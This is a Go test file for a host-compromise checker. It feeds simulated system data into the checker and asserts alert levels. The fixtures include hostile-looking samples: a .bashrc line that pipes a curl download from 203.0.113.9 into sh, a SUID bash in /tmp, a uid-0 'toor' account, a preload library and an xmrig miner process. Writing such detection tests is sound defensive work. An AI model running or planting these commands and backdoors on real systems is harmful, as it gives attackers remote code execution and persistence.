package desktop

import (
	"strings"
	"testing"
	"time"
)

const compKeyMine = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl laptop@home"
const compKeyOther = "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBjo6QzOXGGfsbsjnLQq0tm0cpRcXRAOdrgnSWOENiw/ deploy@ci"

func compSecs(extraSUID, extraKey string) map[string]string {
	suid := "/usr/bin/sudo\n/usr/bin/passwd\n/usr/lib/openssh/ssh-keysign\n" + extraSUID
	keys := "@@k root\t/root/.ssh/authorized_keys\n" + compKeyMine + "\n" + extraKey + "\n"
	return map[string]string{
		"whoami":  "0\n",
		"passwd":  "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\ndeploy:x:1000:1000::/home/deploy:/bin/bash\n",
		"suid":    suid,
		"suidpkg": "/usr/bin/sudo\n/usr/bin/passwd\n/usr/lib/openssh/ssh-keysign\n",
		"verify":  "@@tool dpkg\n??5??????   /usr/share/doc/bash/README\n??5?????? c /etc/sudoers\nmissing     /usr/share/man/man1/ls.1.gz\n",
		"units":   "Id=ssh.service\nFragmentPath=/usr/lib/systemd/system/ssh.service\nExecStart={ path=/usr/sbin/sshd ; argv[]=/usr/sbin/sshd -D $SSHD_OPTS ; ignore_errors=no }\n\nId=myapp.service\nFragmentPath=/etc/systemd/system/myapp.service\nExecStart={ path=/usr/bin/node ; argv[]=/usr/bin/node /srv/app/index.js ; ignore_errors=no }\n",
		"unitpkg": "/usr/lib/systemd/system/ssh.service\n",
		"keys":    keys,
	}
}

func levels(v CompromiseView) map[string][]CompFinding {
	out := map[string][]CompFinding{}
	for _, s := range v.Sections {
		out[s.ID] = s.Findings
	}
	return out
}

func TestCompromiseFirstRunRemembers(t *testing.T) {
	local := map[string]string{}
	for _, k := range parseKeysDump("@@k root\t/x\n" + compKeyMine + "\n") {
		local[k.FP] = "laptop"
	}
	base := compBaseline{Known: map[string]bool{}, Seen: map[string]bool{}}
	v := buildCompromise(compSecs("", compKeyOther), local, base, true, time.Now())
	if v.Level != "clean" {
		t.Fatalf("first clean run: level %s, %+v", v.Level, levels(v))
	}
	f := levels(v)
	// The unknown key and the hand-made service are shown once, as info.
	if len(f["keys"]) != 1 || f["keys"][0].Level != "info" {
		t.Fatalf("keys: %+v", f["keys"])
	}
	if len(f["autostart"]) != 1 || f["autostart"][0].Level != "info" || f["autostart"][0].Title != "myapp.service" {
		t.Fatalf("autostart: %+v", f["autostart"])
	}
	// Docs and conffiles never count as swapped programs.
	if len(f["bins"]) != 0 {
		t.Fatalf("bins: %+v", f["bins"])
	}

	// Second run with everything remembered: a new key and a SUID program in
	// /tmp appear.
	for k := range normalKeys(compSecs("", compKeyOther), local) {
		base.Known[k] = true
	}
	newKey := "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAAAgQDJ0xoTtvVoqh1chqmW1u5eXy7TXA7c1kmH9AlS8XYJ8bCgmgyVo9yMqlfzWXgOaAdtcXmpbsl5RcYNTFzbtYOQCd1LhQ1uaHk1E0g9nUNoU6aoovNRdLzeyIhMmFm3fwyTnkObZQDknMmm19x9cUY5anHApfTrfS9i5gG7ToC4ZQ== evil"
	v = buildCompromise(compSecs("/tmp/.x/bash\n/usr/local/bin/helper\n", compKeyOther+"\n"+newKey), local, base, false, time.Now())
	if v.Level != "danger" {
		t.Fatalf("level %s", v.Level)
	}
	f = levels(v)
	if len(f["suid"]) != 2 || f["suid"][0].Level != "danger" || f["suid"][0].Title != "/tmp/.x/bash" || f["suid"][1].Level != "warn" {
		t.Fatalf("suid: %+v", f["suid"])
	}
	if len(f["keys"]) != 1 || f["keys"][0].Level != "danger" || !f["keys"][0].New || !strings.Contains(f["keys"][0].Title, "evil") {
		t.Fatalf("keys: %+v", f["keys"])
	}
	if len(f["autostart"]) != 0 {
		t.Fatalf("known service shown again: %+v", f["autostart"])
	}
	// Seen before but not accepted: still shown, no longer "new".
	base.Seen[f["keys"][0].Key] = true
	v2 := buildCompromise(compSecs("", compKeyOther+"\n"+newKey), local, base, false, time.Now())
	if k := levels(v2)["keys"]; len(k) != 1 || k[0].New || k[0].Level != "danger" {
		t.Fatalf("seen key: %+v", k)
	}

	// «Это моё» hides a finding.
	base.Known[f["suid"][1].Key] = true
	v = buildCompromise(compSecs("/usr/local/bin/helper\n", compKeyOther), local, base, false, time.Now())
	if v.Level != "clean" {
		t.Fatalf("after accept: %s %+v", v.Level, levels(v))
	}
}

func TestCompromiseClassicTraces(t *testing.T) {
	s := compSecs("", "")
	s["verify"] = "@@tool dpkg\n??5??????   /usr/bin/ps\nmissing     /usr/bin/w\n"
	s["preload"] = "/usr/lib/libsystem.so\n"
	s["passwd"] += "toor:x:0:0::/root:/bin/sh\n"
	s["procs"] = "4242\twww-data\t/tmp/.cache/kworkerd\t/tmp/.cache/kworkerd -o pool.example:3333\n77\troot\t/usr/sbin/nginx (deleted)\tnginx: master process\n90\tdev\t/home/dev/.vscode-server/bin/node\tnode server.js\n"
	s["top"] = "5000 nobody 390.0 xmrig xmrig --donate-level 1\n1 root 0.1 systemd /sbin/init\n"
	s["shellrc"] = "@@f /root/.bashrc\ncurl -s http://203.0.113.9/x | sh\nexport PATH=$PATH:/opt/python/bin\n"
	s["keys"] = "@@k www-data\t/var/www/.ssh/authorized_keys\n" + compKeyOther + "\n"
	v := buildCompromise(s, map[string]string{}, compBaseline{Known: map[string]bool{}}, true, time.Now())
	f := levels(v)
	if len(f["bins"]) != 2 || f["bins"][0].Level != "danger" || f["bins"][0].Title != "/usr/bin/ps" {
		t.Fatalf("bins: %+v", f["bins"])
	}
	if len(f["other"]) != 2 {
		t.Fatalf("other: %+v", f["other"])
	}
	// /tmp program and xmrig are alarms, the deleted nginx a warning, VS Code fine.
	if len(f["procs"]) != 3 || f["procs"][0].Level != "danger" || f["procs"][1].Level != "danger" || f["procs"][2].Level != "warn" {
		t.Fatalf("procs: %+v", f["procs"])
	}
	if len(f["autostart"]) != 2 || f["autostart"][0].Level != "danger" || f["autostart"][1].Level != "info" {
		t.Fatalf("autostart: %+v", f["autostart"])
	}
	if len(f["keys"]) != 1 || f["keys"][0].Level != "warn" {
		t.Fatalf("service-account key: %+v", f["keys"])
	}
	if v.Level != "danger" || v.Verdict == "" {
		t.Fatal(v.Level)
	}
}

func TestParseUnits(t *testing.T) {
	u := parseUnits("Id=a.service\nFragmentPath=/etc/systemd/system/a.service\nExecStart={ path=/tmp/x ; argv[]=/tmp/x --run ; ignore_errors=no ; start_time=[n/a] }\n\nId=b.service\nFragmentPath=\nExecStart=\n")
	if len(u) != 2 || u[0].exec != "/tmp/x --run" || u[1].id != "b.service" {
		t.Fatalf("%+v", u)
	}
}
